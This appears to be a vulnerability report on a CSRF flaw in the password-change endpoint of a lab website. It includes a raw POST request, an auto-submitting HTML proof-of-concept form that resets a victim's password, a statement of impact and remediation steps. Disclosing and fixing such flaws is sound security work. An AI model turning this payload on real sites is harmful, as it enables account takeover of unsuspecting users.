## Title
CSRF Password Change - Unprotected Account Settings

## Description
**Affected URL:** https://security.pwnedbox.site/

The account password update functionality is vulnerable to Cross-Site Request Forgery (CSRF). The application does not adequately verify whether a password change request was intentionally initiated by the authenticated user.

An attacker can create a malicious HTML page that automatically submits a password change request to `/index.php?action=settings` using the victim's authenticated session. This allows an attacker to set a password of their choice without the victim's explicit consent.

## Steps to Reproduce
1. Log in to the victim account and navigate to Account Settings.
2. Capture the password change request using Burp Suite.
3. Generate a CSRF PoC containing the `new_password` and `confirm_password` parameters.
4. Open the generated HTML page in the victim's authenticated browser.
5. Verify that the application displays a successful password update message.

## POC (Proof of Concept)
**Lab Address:** https://security.pwnedbox.site/

**Affected Endpoint:** `/index.php?action=settings`

**HTTP Method:** POST

**Vulnerable Parameters:** `new_password`, `confirm_password`

**Request:**
```http
POST /index.php?action=settings HTTP/2
Host: security.pwnedbox.site
Content-Type: application/x-www-form-urlencoded
Cookie: PULSE_SESSID=<victim-session>

new_password=hello%40123&confirm_password=hello%40123
```

**CSRF PoC HTML:**
```html
<html>
<body>
<form action="https://security.pwnedbox.site/index.php?action=settings"
      method="POST">
    <input type="hidden" name="new_password" value="hello@123">
    <input type="hidden" name="confirm_password" value="hello@123">
    <input type="submit" value="Submit Request">
</form>
<script>
    document.forms[0].submit();
</script>
</body>
</html>
```

**Observed Result:**
- The CSRF page automatically submitted the password change request.
- The victim's account password was successfully updated.
- The application displayed: **"Your password has been updated successfully."**

**Screenshot Evidence:**
1. Victim and attacker account profiles displayed in separate browser sessions.
<img width="1919" height="1021" alt="image" src="https://github.com/user-attachments/assets/146ca92a-ecea-4c94-ad3b-c5e98d87ced0" />

2. Burp Suite showing the password change POST request and parameters.
<img width="1919" height="1021" alt="image" src="https://github.com/user-attachments/assets/0e283f8c-cb3e-4ce3-94d0-af941feff61d" />

3. Burp CSRF PoC generator displaying the automatically submitted HTML form.
<img width="798" height="799" alt="image" src="https://github.com/user-attachments/assets/257be5a5-1972-4d68-942f-dddddf756349" />

4. Browser displaying the generated CSRF PoC page.
<img width="1919" height="994" alt="image" src="https://github.com/user-attachments/assets/ec32d7e3-d9bc-4fa8-aedd-f582f21d397e" />

5. Victim account displaying the successful password update confirmation.
<img width="1915" height="979" alt="image" src="https://github.com/user-attachments/assets/9b99af24-80e2-4402-b4ff-5b40170ea64c" />


## Impact
An attacker can change a victim's account password without their knowledge or consent.

- Unauthorized modification of account credentials.
- Potential account takeover using an attacker-controlled password.
- Victims may lose access to their accounts after their existing sessions expire or they log out.

## Remediation
1. Implement anti-CSRF tokens and validate them on every password change request.
2. Require the victim's current password before allowing a password change.
3. Validate the `Origin` and `Referer` headers as additional CSRF protection.
4. Configure session cookies with the `SameSite` attribute.
5. Notify users through their registered email address whenever their password is changed.
